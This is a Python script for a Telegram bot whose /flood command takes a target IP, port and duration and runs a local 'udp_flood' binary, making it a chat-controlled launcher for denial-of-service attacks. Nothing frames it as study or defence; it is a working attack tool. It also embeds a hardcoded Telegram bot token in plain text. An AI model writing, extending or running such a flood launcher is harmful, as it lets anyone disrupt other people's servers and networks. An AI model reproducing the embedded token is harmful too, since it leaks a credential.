import subprocess
from telegram import Update
from telegram.ext import Updater, CommandHandler, CallbackContext

# Rust binary path
RUST_BINARY_PATH = './udp_flood'  # Adjust if needed

def start(update: Update, context: CallbackContext):
    update.message.reply_text(
        "Hi! Use /flood <ip> <port> <duration_seconds> to start UDP flood.\n"
        "Example: /flood 127.0.0.1 9999 10"
    )

def flood(update: Update, context: CallbackContext):
    args = context.args
    if len(args) != 3:
        update.message.reply_text("Usage: /flood <ip> <port> <duration_seconds>")
        return

    ip, port_str, duration_str = args

    try:
        port = int(port_str)
        duration = int(duration_str)
    except ValueError:
        update.message.reply_text("Port and duration must be integers.")
        return

    # Run Rust binary with parameters
    try:
        result = subprocess.run([RUST_BINARY_PATH, ip, str(port), str(duration)],
                                capture_output=True, text=True, check=True)
        update.message.reply_text(f"Flood started:\n{result.stdout}")
    except subprocess.CalledProcessError as e:
        update.message.reply_text(f"Error running flood:\n{e.stderr}")

def main():
    TOKEN = "8154137312:AAG4gvjqJH_VKYSybFPlXIuBONCaQYcCKxo"  # Apna token daal

    updater = Updater(TOKEN)
    dp = updater.dispatcher

    dp.add_handler(CommandHandler("start", start))
    dp.add_handler(CommandHandler("flood", flood))

    updater.start_polling()
    updater.idle()

if __name__ == "__main__":
    main()
    